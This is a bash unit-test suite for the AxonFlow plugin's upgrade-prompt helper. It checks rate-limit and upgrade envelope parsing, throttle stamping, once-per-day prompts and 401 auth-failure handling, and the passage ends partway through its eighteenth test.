#!/usr/bin/env bash
# Unit tests for scripts/upgrade-prompt.sh — upgrade envelope handling.
#
# Exercises every branch of axonflow_handle_envelope_response +
# axonflow_throttle_active using captured envelope shapes that match the
# locked wire contract from
# axonflow-enterprise/platform/agent/community_saas_ratelimit_response.go.
#
# Each fixture body is a verbatim copy of what the agent emits — generated
# from `runtime-e2e/v1_pro_envelope_surface/EVIDENCE/<utc-ts>/envelope_body.json`
# (real wire) and the `community_saas_ratelimit_response_test.go` golden
# files. Edits to the locked envelope shape MUST flow through both that Go
# test and these fixtures.
#
# These run on every PR (`./tests/test-hooks.sh` companion). The runtime-e2e
# harness runs against try.getaxonflow.com but requires AWS access for the
# DB-seed path, so this unit suite is the always-on safety net.

set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
PLUGIN_DIR="$(cd "$SCRIPT_DIR/.." && pwd)"
HELPER="$PLUGIN_DIR/scripts/upgrade-prompt.sh"

if [ ! -f "$HELPER" ]; then
  echo "FAIL: $HELPER not found"
  exit 1
fi
if ! command -v jq >/dev/null 2>&1; then
  echo "SKIP: jq not on PATH"
  exit 0
fi

PASS=0
FAIL=0

assert_eq() {
  local desc="$1" expected="$2" actual="$3"
  if [ "$expected" = "$actual" ]; then
    echo "  PASS: $desc"
    PASS=$((PASS + 1))
  else
    echo "  FAIL: $desc (expected '$expected', got '$actual')"
    FAIL=$((FAIL + 1))
  fi
}

assert_contains() {
  local desc="$1" haystack="$2" needle="$3"
  if echo "$haystack" | grep -qF "$needle"; then
    echo "  PASS: $desc"
    PASS=$((PASS + 1))
  else
    echo "  FAIL: $desc (expected to find '$needle' in:)"
    echo "$haystack" | head -5 | sed 's/^/    /'
    FAIL=$((FAIL + 1))
  fi
}

assert_not_contains() {
  local desc="$1" haystack="$2" needle="$3"
  if ! echo "$haystack" | grep -qF "$needle"; then
    echo "  PASS: $desc"
    PASS=$((PASS + 1))
  else
    echo "  FAIL: $desc (expected NOT to find '$needle' in:)"
    echo "$haystack" | head -5 | sed 's/^/    /'
    FAIL=$((FAIL + 1))
  fi
}

# Each test runs in a subshell that emits "PASS_INC=N FAIL_INC=N" on its
# last line; the parent reads that line and increments the running totals.
# Subshell isolation is required because:
#   - upgrade-prompt.sh's _AXONFLOW_UPGRADE_PROMPT_LOADED guard would
#     otherwise short-circuit re-sourcing (functions defined once, never
#     re-bound to a fresh XDG_CACHE_HOME).
#   - Once-per-day stamps live in $XDG_CACHE_HOME and bleed across tests
#     unless each test gets a fresh cache.
run_test() {
  local name="$1"
  shift
  echo
  echo "=== $name ==="
  local out
  out=$(
    (
      PASS=0
      FAIL=0
      "$@"
      echo "TEST_RESULT_PASS=$PASS"
      echo "TEST_RESULT_FAIL=$FAIL"
    )
  )
  # Print everything except the magic trailers so the human sees the
  # PASS/FAIL lines in real-time order.
  echo "$out" | grep -v '^TEST_RESULT_'
  local sub_pass sub_fail
  sub_pass=$(echo "$out" | awk -F= '/^TEST_RESULT_PASS=/{print $2}')
  sub_fail=$(echo "$out" | awk -F= '/^TEST_RESULT_FAIL=/{print $2}')
  PASS=$((PASS + ${sub_pass:-0}))
  FAIL=$((FAIL + ${sub_fail:-0}))
}

mk_tmp_cache() {
  local d
  d=$(mktemp -d -t axonflow-upprompt.XXXXXX)
  echo "$d"
}

mk_body_429_daily_quota() {
  cat <<'EOF'
{
  "error": "Daily request limit reached. Resets at midnight UTC.",
  "limit_type": "daily_quota",
  "tier": "Free",
  "limit": 200,
  "remaining": 0,
  "window": "daily_utc",
  "resets_at": "2099-12-31T23:59:59Z",
  "upgrade": {
    "tier": "HostedStarter",
    "wording": "Daily limit reached on Free tier (200 events). Hosted Starter replaces the daily limit with a monthly allowance. Resets at midnight UTC.",
    "compare_url": "https://getaxonflow.com/pricing/",
    "buy_url": "https://example.test/hosted-starter/buy"
  }
}
EOF
}

# Older servers (before Plugin Pro was retired) send upgrade.tier "Pro"; this
# fixture keeps that shape so the plugin's display stays compatible with them.
mk_body_403_active_policies() {
  cat <<'EOF'
{
  "error": "Free tier supports 2 active custom policies. Delete one to make room, or Pro removes the cap.",
  "limit_type": "active_policies",
  "tier": "Free",
  "limit": 2,
  "remaining": 0,
  "upgrade": {
    "tier": "Pro",
    "wording": "Free tier supports 2 active custom policies. Delete one to make room, or Pro removes the cap.",
    "compare_url": "https://getaxonflow.com/pricing/",
    "buy_url": "https://buy.stripe.com/test_retired_link"
  }
}
EOF
}

# JSON-RPC wrapped envelope (returned by /api/v1/mcp-server tools/call when
# enforceMCPToolGate fires writeMCPGateError — see mcp_v1_pro_tools.go).
mk_body_jsonrpc_wrapped_envelope() {
  cat <<'EOF'
{
  "jsonrpc": "2.0",
  "id": "call-1",
  "result": {
    "content": [
      {
        "type": "text",
        "text": "{\n  \"error\": \"Free tier supports 2 active custom policies. Delete one to make room, or Pro removes the cap.\",\n  \"limit_type\": \"active_policies\",\n  \"tier\": \"Free\",\n  \"limit\": 2,\n  \"remaining\": 0,\n  \"upgrade\": {\n    \"tier\": \"Pro\",\n    \"wording\": \"Free tier supports 2 active custom policies. Delete one to make room, or Pro removes the cap.\",\n    \"compare_url\": \"https://getaxonflow.com/pricing/\",\n    \"buy_url\": \"https://buy.stripe.com/test_retired_link\"\n  }\n}"
      }
    ],
    "isError": true
  }
}
EOF
}

mk_headers_429_with_retry_after() {
  cat <<'EOF'
HTTP/2 429
content-type: application/json
x-axonflow-tier-limit: daily_quota
x-axonflow-upgrade-url: https://getaxonflow.com/pricing/
retry-after: 3600
date: Thu, 07 May 2026 00:25:10 GMT
EOF
}

mk_headers_403_no_retry_after() {
  cat <<'EOF'
HTTP/2 403
content-type: application/json
x-axonflow-tier-limit: active_policies
x-axonflow-upgrade-url: https://getaxonflow.com/pricing/
date: Thu, 07 May 2026 00:25:10 GMT
EOF
}

mk_body_legacy_429_no_envelope() {
  # Legacy / older self-hosted stacks that haven't been updated to the
  # V1 envelope shape — body is a bare error string.
  cat <<'EOF'
{"error": "Rate limit exceeded (20 req/min). Try again shortly."}
EOF
}

# ---------------------------------------------------------------------------
# Test 1: 429 daily-quota envelope is detected, wording surfaced, throttle
# stamped from resets_at.
# ---------------------------------------------------------------------------
test_429_daily_quota() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr_out
  body=$(mktemp); mk_body_429_daily_quota >"$body"
  headers=$(mktemp); mk_headers_429_with_retry_after >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "429" "$body" "$headers" 2>"$stderr_out"
  local rc=$?

  assert_eq "rc == 0 (envelope detected)" "0" "$rc"
  assert_contains "stderr states the limit fact" "$(cat "$stderr_out")" "Daily governed-event limit reached (limit 200)"
  assert_not_contains "stderr does not echo the server's upsell wording" "$(cat "$stderr_out")" "replaces the daily limit"
  assert_contains "stderr points at the public pricing page" "$(cat "$stderr_out")" "Upgrade to Hosted Starter: https://getaxonflow.com/pricing/"
  assert_not_contains "stderr does not print the envelope buy_url" "$(cat "$stderr_out")" "example.test/hosted-starter/buy"
  assert_not_contains "stderr carries no buy.stripe.com URL" "$(cat "$stderr_out")" "buy.stripe.com"

  # Throttle file stamped, deadline in the future.
  local tf="$cache/axonflow/throttle-until"
  assert_eq "throttle file exists" "yes" "$([ -f "$tf" ] && echo yes || echo no)"
  if [ -f "$tf" ]; then
    local epoch; epoch=$(awk 'NR==1 {print $1}' "$tf")
    local now; now=$(date -u +%s)
    if [ -n "$epoch" ] && [ "$epoch" -gt "$now" ]; then
      assert_eq "deadline in the future" "yes" "yes"
    else
      assert_eq "deadline in the future" "yes" "no (epoch=$epoch now=$now)"
    fi
  fi

  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 2: 403 active_policies envelope (no resets_at, no Retry-After) still
# stamps a short throttle deadline so the next call backs off briefly.
# ---------------------------------------------------------------------------
test_403_active_policies() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr_out
  body=$(mktemp); mk_body_403_active_policies >"$body"
  headers=$(mktemp); mk_headers_403_no_retry_after >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "403" "$body" "$headers" 2>"$stderr_out"
  local rc=$?

  assert_eq "rc == 0 (envelope detected)" "0" "$rc"
  assert_contains "stderr carries the active_policies fact" "$(cat "$stderr_out")" "Active custom policy limit reached"

  local tf="$cache/axonflow/throttle-until"
  assert_eq "throttle file exists despite no resets_at" "yes" "$([ -f "$tf" ] && echo yes || echo no)"

  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 3: JSON-RPC wrapped envelope (the shape returned on the MCP path
# by writeMCPGateError) is parsed via the dual-shape branch.
# ---------------------------------------------------------------------------
test_jsonrpc_wrapped_envelope() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr_out
  body=$(mktemp); mk_body_jsonrpc_wrapped_envelope >"$body"
  # MCP path returns 200 OK with the gate result inside JSON-RPC; the
  # helper still treats it as envelope-bearing because limit_type is
  # present in the wrapped text. Documented behaviour.
  headers=$(mktemp); mk_headers_403_no_retry_after >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "403" "$body" "$headers" 2>"$stderr_out"
  local rc=$?

  assert_eq "rc == 0 (wrapped envelope detected)" "0" "$rc"
  assert_contains "stderr carries the wrapped active_policies fact" "$(cat "$stderr_out")" "Active custom policy limit reached"

  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 4: legacy 429 (no envelope, just bare error) — helper returns
# non-zero so caller's existing fall-open path runs unchanged. Critical
# guard: older self-hosted stacks must NOT see new behaviour.
# ---------------------------------------------------------------------------
test_legacy_429_no_envelope_preserves_behaviour() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr_out
  body=$(mktemp); mk_body_legacy_429_no_envelope >"$body"
  headers=$(mktemp); echo "" >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "429" "$body" "$headers" 2>"$stderr_out"
  local rc=$?

  assert_eq "rc != 0 (no envelope; caller falls through)" "1" "$rc"

  # Throttle file MUST NOT be stamped — caller's normal path runs.
  local tf="$cache/axonflow/throttle-until"
  assert_eq "throttle file NOT stamped on legacy 429" "no" "$([ -f "$tf" ] && echo yes || echo no)"

  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 5: non-429/403 status (e.g. 200) is rejected immediately — even
# if the body were envelope-shaped, we don't fire on success codes.
# ---------------------------------------------------------------------------
test_non_4xx_status_ignored() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers
  body=$(mktemp); mk_body_429_daily_quota >"$body"
  headers=$(mktemp); mk_headers_429_with_retry_after >"$headers"

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "200" "$body" "$headers" 2>/dev/null
  local rc=$?
  assert_eq "rc != 0 for HTTP 200" "1" "$rc"

  axonflow_handle_envelope_response "500" "$body" "$headers" 2>/dev/null
  rc=$?
  assert_eq "rc != 0 for HTTP 500" "1" "$rc"

  rm -f "$body" "$headers"
}

# ---------------------------------------------------------------------------
# Test 6: once-per-UTC-day stamp suppresses the wording on the second
# invocation against the same envelope.
# ---------------------------------------------------------------------------
test_once_per_day_stamp() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr1 stderr2
  body=$(mktemp); mk_body_429_daily_quota >"$body"
  headers=$(mktemp); mk_headers_429_with_retry_after >"$headers"
  stderr1=$(mktemp)
  stderr2=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "429" "$body" "$headers" 2>"$stderr1"
  axonflow_handle_envelope_response "429" "$body" "$headers" 2>"$stderr2"

  assert_contains "first invocation prints wording" "$(cat "$stderr1")" "Daily governed-event limit reached"
  assert_not_contains "second invocation suppresses wording (once-per-day)" \
    "$(cat "$stderr2")" "Daily governed-event limit reached"

  rm -f "$body" "$headers" "$stderr1" "$stderr2"
}

# ---------------------------------------------------------------------------
# Test 7: axonflow_throttle_active reflects the stamped deadline.
#   - no stamp → returns 1 (no throttle)
#   - future-epoch stamp → returns 0 (active)
#   - past-epoch stamp → returns 1 + clears the file
# ---------------------------------------------------------------------------
test_throttle_active_states() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  # shellcheck disable=SC1090
  . "$HELPER"

  # Case A: no file
  axonflow_throttle_active
  assert_eq "no stamp → throttle inactive" "1" "$?"

  # Case B: future epoch
  mkdir -p "$cache/axonflow"
  echo "9999999999 daily_quota" >"$cache/axonflow/throttle-until"
  axonflow_throttle_active
  assert_eq "future epoch → throttle active" "0" "$?"

  # Case C: past epoch — should clear the file
  echo "1 daily_quota" >"$cache/axonflow/throttle-until"
  axonflow_throttle_active
  assert_eq "past epoch → throttle inactive" "1" "$?"
  assert_eq "past-epoch stamp file cleared" "no" \
    "$([ -f "$cache/axonflow/throttle-until" ] && echo yes || echo no)"
}

# ---------------------------------------------------------------------------
# Test 8: helper writes nothing to stdout (stdout is reserved for the
# Claude Code hook protocol; any byte breaks the parser).
# ---------------------------------------------------------------------------
test_no_stdout_bytes() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stdout_out
  body=$(mktemp); mk_body_429_daily_quota >"$body"
  headers=$(mktemp); mk_headers_429_with_retry_after >"$headers"
  stdout_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "429" "$body" "$headers" >"$stdout_out" 2>/dev/null
  local size; size=$(wc -c <"$stdout_out" | tr -d ' ')
  assert_eq "stdout is empty" "0" "$size"

  rm -f "$body" "$headers" "$stdout_out"
}

# ---------------------------------------------------------------------------
# Test 9: HTTP 401 → axonflow_handle_auth_failure stamps a 5-minute throttle
# with limit_type=auth_failure + emits the credential-refresh nudge to
# stderr. Regression guard for axonflow-enterprise#2275 (auth-storm retry
# loop: 716 × 401 in 24h from a single source IP because 401 wasn't
# detected by the envelope handler).
# ---------------------------------------------------------------------------
test_401_auth_failure_stamps_throttle() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"
  # Ensure the test doesn't inherit a custom cooldown from the host env.
  unset AXONFLOW_AUTH_FAILURE_COOLDOWN_SECONDS

  local body headers stderr_out
  body=$(mktemp); echo '{"error":"invalid credentials"}' >"$body"
  headers=$(mktemp); printf 'HTTP/2 401\r\ncontent-type: application/json\r\n' >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  local now_before; now_before=$(date -u +%s)
  axonflow_handle_auth_failure "401" "$body" "$headers" 2>"$stderr_out"
  local rc=$?

  assert_eq "rc == 0 (401 detected)" "0" "$rc"
  assert_contains "stderr names HTTP 401" "$(cat "$stderr_out")" "Authentication failed (HTTP 401)"
  assert_contains "stderr names 5-minute pause" "$(cat "$stderr_out")" "paused for 5 minutes"
  assert_contains "stderr links to dashboard for credential refresh" \
    "$(cat "$stderr_out")" "https://getaxonflow.com/dashboard"

  # Throttle file written with auth_failure limit_type and deadline ~ now + 300.
  local tf="$cache/axonflow/throttle-until"
  assert_eq "throttle file exists" "yes" "$([ -f "$tf" ] && echo yes || echo no)"
  if [ -f "$tf" ]; then
    local epoch limit
    epoch=$(awk 'NR==1 {print $1}' "$tf")
    limit=$(awk 'NR==1 {print $2}' "$tf")
    assert_eq "limit_type stamped as auth_failure" "auth_failure" "$limit"
    # Deadline must sit in the (now+290, now+310) window — allow ±10s wall-clock
    # slack so this assertion isn't flaky on a busy CI runner without losing
    # the mutation-test value (a cooldown of 0 collapses to 'now' which is
    # well outside the lower bound and trips the assertion).
    local now_after; now_after=$(date -u +%s)
    local floor=$((now_before + 290))
    local ceil=$((now_after + 310))
    if [ -n "$epoch" ] && [ "$epoch" -ge "$floor" ] && [ "$epoch" -le "$ceil" ]; then
      assert_eq "deadline ~ now + 300s" "yes" "yes"
    else
      assert_eq "deadline ~ now + 300s" "yes" \
        "no (epoch=$epoch, floor=$floor, ceil=$ceil)"
    fi
  fi

  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 10: non-401 statuses (403, 429, 500, network failure as empty string)
# are NOT handled by axonflow_handle_auth_failure. Critical guard so the
# 401 path doesn't shadow the existing 429/403 envelope path or stamp a
# throttle on transient 5xx (which would unnecessarily silence governance).
# ---------------------------------------------------------------------------
test_non_401_statuses_not_handled() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers
  body=$(mktemp); echo '{}' >"$body"
  headers=$(mktemp); echo "" >"$headers"

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_auth_failure "403" "$body" "$headers" 2>/dev/null
  assert_eq "rc != 0 for HTTP 403 (envelope handler owns this)" "1" "$?"
  axonflow_handle_auth_failure "429" "$body" "$headers" 2>/dev/null
  assert_eq "rc != 0 for HTTP 429 (envelope handler owns this)" "1" "$?"
  axonflow_handle_auth_failure "500" "$body" "$headers" 2>/dev/null
  assert_eq "rc != 0 for HTTP 500 (transient, fall through)" "1" "$?"
  axonflow_handle_auth_failure "200" "$body" "$headers" 2>/dev/null
  assert_eq "rc != 0 for HTTP 200 (success, fall through)" "1" "$?"
  axonflow_handle_auth_failure "" "$body" "$headers" 2>/dev/null
  assert_eq "rc != 0 for empty status (curl network failure)" "1" "$?"

  # Throttle file MUST NOT exist after any of the above.
  local tf="$cache/axonflow/throttle-until"
  assert_eq "throttle file NOT stamped on non-401" "no" \
    "$([ -f "$tf" ] && echo yes || echo no)"

  rm -f "$body" "$headers"
}

# ---------------------------------------------------------------------------
# Test 11: second consecutive 401 within the same UTC day suppresses the
# stderr prompt (one-time-per-day stamp), but still re-stamps the throttle
# deadline. Matches the envelope-prompt behaviour.
# ---------------------------------------------------------------------------
test_401_prompt_once_per_day() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"
  unset AXONFLOW_AUTH_FAILURE_COOLDOWN_SECONDS

  local body headers stderr1 stderr2
  body=$(mktemp); echo '{}' >"$body"
  headers=$(mktemp); echo "" >"$headers"
  stderr1=$(mktemp)
  stderr2=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_auth_failure "401" "$body" "$headers" 2>"$stderr1"
  axonflow_handle_auth_failure "401" "$body" "$headers" 2>"$stderr2"

  assert_contains "first 401 prints credential-refresh nudge" \
    "$(cat "$stderr1")" "Authentication failed (HTTP 401)"
  assert_not_contains "second 401 suppresses nudge (once-per-day stamp)" \
    "$(cat "$stderr2")" "Authentication failed (HTTP 401)"

  # Throttle file still present (re-stamped on second 401).
  local tf="$cache/axonflow/throttle-until"
  assert_eq "throttle file still present after second 401" "yes" \
    "$([ -f "$tf" ] && echo yes || echo no)"

  rm -f "$body" "$headers" "$stderr1" "$stderr2"
}

# ---------------------------------------------------------------------------
# Test 12: stdout is empty under the 401 path — stdout is the Claude Code
# hook protocol surface and any byte breaks the parser.
# ---------------------------------------------------------------------------
test_401_no_stdout_bytes() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stdout_out
  body=$(mktemp); echo '{}' >"$body"
  headers=$(mktemp); echo "" >"$headers"
  stdout_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_auth_failure "401" "$body" "$headers" >"$stdout_out" 2>/dev/null
  local size; size=$(wc -c <"$stdout_out" | tr -d ' ')
  assert_eq "stdout is empty on 401 path" "0" "$size"

  rm -f "$body" "$headers" "$stdout_out"
}

# ---------------------------------------------------------------------------
# Test 13: separate-stamp regression guard (v1.5.2 follow-up to v1.5.1).
#
# Pre-1.5.2 the 401 nudge piggy-backed on `_AXONFLOW_PROMPT_STAMP`, which
# meant a tier-limit upgrade-prompt earlier in the day would silently
# suppress a later credential-refresh nudge — closing the same auth-storm
# loop axonflow-enterprise#2275 was meant to prevent (the operator never
# sees the "refresh your credentials" message because the envelope handler
# had stamped the shared file an hour ago for a 429).
#
# Regression scenario:
#   1. Pre-stamp `upgrade-prompt-last-shown` with today's UTC date
#      (simulates an earlier envelope nudge or any prior 401 nudge under
#      the old design).
#   2. Call `axonflow_handle_auth_failure 401 ...` (fresh handler invocation
#      that hasn't yet stamped the auth-failure file).
#   3. Assert the nudge appears on stderr — the auth-prompt stamp is a
#      separate file, so the shared envelope stamp must not gate it.
#
# Mutation proof: revert _AXONFLOW_AUTH_PROMPT_STAMP back to the shared
# _AXONFLOW_PROMPT_STAMP path AND `_axonflow_should_show_auth_prompt_today`
# back to `_axonflow_should_show_prompt_today` — both halves of the fix
# are needed and this test fails (stderr is empty) if either is reverted.
# Verified manually 2026-05-20.
# ---------------------------------------------------------------------------
test_401_separate_stamp_not_suppressed_by_envelope_stamp() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"
  unset AXONFLOW_AUTH_FAILURE_COOLDOWN_SECONDS

  # Pre-stamp the envelope's once-per-day file with today's UTC date,
  # simulating an earlier upgrade-prompt nudge (or any prior caller of
  # `_axonflow_should_show_prompt_today`).
  mkdir -p "$cache/axonflow"
  local today; today=$(date -u +%Y-%m-%d)
  echo "$today" >"$cache/axonflow/upgrade-prompt-last-shown"

  local body headers stderr_out
  body=$(mktemp); echo '{"error":"invalid credentials"}' >"$body"
  headers=$(mktemp); printf 'HTTP/2 401\r\n' >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_auth_failure "401" "$body" "$headers" 2>"$stderr_out"
  local rc=$?

  assert_eq "rc == 0 (401 still detected)" "0" "$rc"
  # Critical assertion: the credential-refresh nudge MUST fire even though
  # the envelope's stamp file already carries today's date.
  assert_contains "401 nudge fires despite pre-stamped upgrade-prompt file" \
    "$(cat "$stderr_out")" "Authentication failed (HTTP 401)"
  assert_contains "dashboard link present" \
    "$(cat "$stderr_out")" "https://getaxonflow.com/dashboard"

  # The auth-failure stamp is now its own file — verify the new file
  # landed (and the envelope file is unchanged from the pre-stamp).
  assert_eq "separate auth-prompt stamp file written" "yes" \
    "$([ -f "$cache/axonflow/auth-failure-prompt-last-shown" ] && echo yes || echo no)"
  assert_eq "envelope stamp file untouched by auth-failure path" "$today" \
    "$(awk 'NR==1 {print $1}' "$cache/axonflow/upgrade-prompt-last-shown")"

  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 14: inverse cross-stamp isolation — pre-stamping the auth-failure
# file does NOT suppress an envelope-handler nudge. Belt-and-suspenders
# guard so a future refactor doesn't accidentally re-share the stamp in
# the other direction.
# ---------------------------------------------------------------------------
test_envelope_not_suppressed_by_auth_stamp() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  # Pre-stamp the auth-failure file with today's UTC date.
  mkdir -p "$cache/axonflow"
  local today; today=$(date -u +%Y-%m-%d)
  echo "$today" >"$cache/axonflow/auth-failure-prompt-last-shown"

  local body headers stderr_out
  body=$(mktemp); mk_body_429_daily_quota >"$body"
  headers=$(mktemp); mk_headers_429_with_retry_after >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "429" "$body" "$headers" 2>"$stderr_out"
  assert_contains "envelope wording fires despite pre-stamped auth-failure file" \
    "$(cat "$stderr_out")" "Daily governed-event limit reached"

  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 15: the prompt is the plugin's OWN text, never the server's upsell
# wording. upgrade.tier "HostedStarter" adds the Hosted Starter link;
# any other value (an older server's "Pro") prints the limit fact only.
# ---------------------------------------------------------------------------
test_upgrade_tier_display_both_values() {
  local tier body stderr_out cache rc
  for tier in Pro HostedStarter; do
    cache=$(mk_tmp_cache)
    export XDG_CACHE_HOME="$cache"
    unset _AXONFLOW_UPGRADE_PROMPT_LOADED
    # shellcheck disable=SC1090
    . "$HELPER"
    body=$(mktemp)
    printf '{"error":"limit","limit_type":"daily_quota","tier":"Free","limit":200,"upgrade":{"tier":"%s","wording":"SERVER-UPSELL Pro raises this to 2,000/day.","compare_url":"https://example.test/compare","buy_url":"https://example.test/buy"}}' "$tier" >"$body"
    stderr_out=$(mktemp)
    axonflow_handle_envelope_response "429" "$body" /dev/null 2>"$stderr_out"
    rc=$?
    assert_eq "tier=$tier: envelope detected" "0" "$rc"
    assert_contains "tier=$tier: states the limit fact" "$(cat "$stderr_out")" "Daily governed-event limit reached (limit 200)"
    assert_not_contains "tier=$tier: server upsell wording not printed" "$(cat "$stderr_out")" "SERVER-UPSELL"
    assert_eq "tier=$tier: no 'Pro' in the prompt" "no" "$(grep -qw 'Pro' "$stderr_out" && echo yes || echo no)"
    if [ "$tier" = "HostedStarter" ]; then
      assert_contains "tier=$tier: names Hosted Starter with the pricing page" "$(cat "$stderr_out")" "Upgrade to Hosted Starter: https://getaxonflow.com/pricing/"
      assert_not_contains "tier=$tier: no buy_url" "$(cat "$stderr_out")" "example.test/buy"
      assert_not_contains "tier=$tier: no compare_url" "$(cat "$stderr_out")" "example.test/compare"
    else
      assert_not_contains "tier=$tier: no upgrade line" "$(cat "$stderr_out")" "Upgrade"
      assert_not_contains "tier=$tier: no buy_url" "$(cat "$stderr_out")" "example.test/buy"
    fi
    rm -rf "$body" "$stderr_out" "$cache"
  done
}

# ---------------------------------------------------------------------------
# Test 16: an envelope with no upgrade object prints the limit fact only;
# no upsell, no Plugin Pro, no price.
# ---------------------------------------------------------------------------
test_fallback_wording_names_hosted_starter() {
  local cache body stderr_out
  cache=$(mk_tmp_cache)
  export XDG_CACHE_HOME="$cache"
  unset _AXONFLOW_UPGRADE_PROMPT_LOADED
  # shellcheck disable=SC1090
  . "$HELPER"
  body=$(mktemp)
  printf '%s' '{"limit_type":"daily_quota","tier":"Free"}' >"$body"
  stderr_out=$(mktemp)
  axonflow_handle_envelope_response "429" "$body" /dev/null 2>"$stderr_out"
  assert_contains "no upgrade object: limit fact printed" "$(cat "$stderr_out")" "Daily governed-event limit reached"
  assert_not_contains "no upgrade object: no upgrade line" "$(cat "$stderr_out")" "Upgrade"
  assert_eq "no upgrade object: no 'Pro' or price" "no" "$(grep -qE '(^|[^A-Za-z])Pro([^A-Za-z]|$)|[$][0-9]|9[.]99' "$stderr_out" && echo yes || echo no)"
  assert_eq "deny reason and post alert have no 'Pro'" "no" "$(printf '%s\n%s\n' "$AXONFLOW_LIMIT_DENY_REASON" "$AXONFLOW_LIMIT_POST_ALERT" | grep -qw 'Pro' && echo yes || echo no)"
  rm -rf "$body" "$stderr_out" "$cache"
}

# ---------------------------------------------------------------------------
# Test 17: a buy_url on buy.stripe.com (older self-hosted servers) is never
# printed. The link is always the public pricing page, never buy_url or
# compare_url.
# ---------------------------------------------------------------------------
test_stripe_buy_url_never_printed() {
  local cache body stderr_out case_name compare want
  for case_name in with_compare without_compare; do
    cache=$(mk_tmp_cache)
    export XDG_CACHE_HOME="$cache"
    unset _AXONFLOW_UPGRADE_PROMPT_LOADED
    # shellcheck disable=SC1090
    . "$HELPER"
    if [ "$case_name" = "with_compare" ]; then
      compare=',"compare_url":"https://example.test/compare"'; want="https://getaxonflow.com/pricing/"
    else
      compare=''; want="https://getaxonflow.com/pricing/"
    fi
    body=$(mktemp)
    printf '{"limit_type":"active_policies","tier":"Free","limit":2,"upgrade":{"tier":"HostedStarter","wording":"x","buy_url":"https://buy.stripe.com/test_retired_link"%s}}' "$compare" >"$body"
    stderr_out=$(mktemp)
    axonflow_handle_envelope_response "403" "$body" /dev/null 2>"$stderr_out"
    assert_not_contains "$case_name: buy.stripe.com URL NOT printed" "$(cat "$stderr_out")" "buy.stripe.com"
    assert_contains "$case_name: link is the pricing page $want" "$(cat "$stderr_out")" "Upgrade to Hosted Starter: $want"
    assert_not_contains "$case_name: no compare_url" "$(cat "$stderr_out")" "example.test/compare"
    rm -rf "$body" "$stderr_out" "$cache"
  done
}

# ---------------------------------------------------------------------------
# Test 18: an older server's envelope (tier Pro, Pro wording, Stripe link)
# prints the limit fact only.
# ---------------------------------------------------------------------------
test_older_server_envelope_prints_fact_only() {
  local cache body stderr_out
  cache=$(mk_tmp_cache)
  export XDG_CACHE_HOME="$cache"
  unset _AXONFLOW_UPGRADE_PROMPT_LOADED
  # shellcheck disable=SC1090
  . "$HELPER"
  body=$(mktemp); mk_body_403_active_policies >"$body"
  stderr_out=$(mktemp)
  axonflow_handle_envelope_response "403" "$body" /dev/null 2>"$stderr_out"
  assert_contains "older server: limit fact printed" "$(cat "$stderr_out")" "Active custom policy limit reached (limit 2)"
  assert_not_contains "older server: Pro wording not printed" "$(cat "$stderr_out")" "Pro removes the cap"
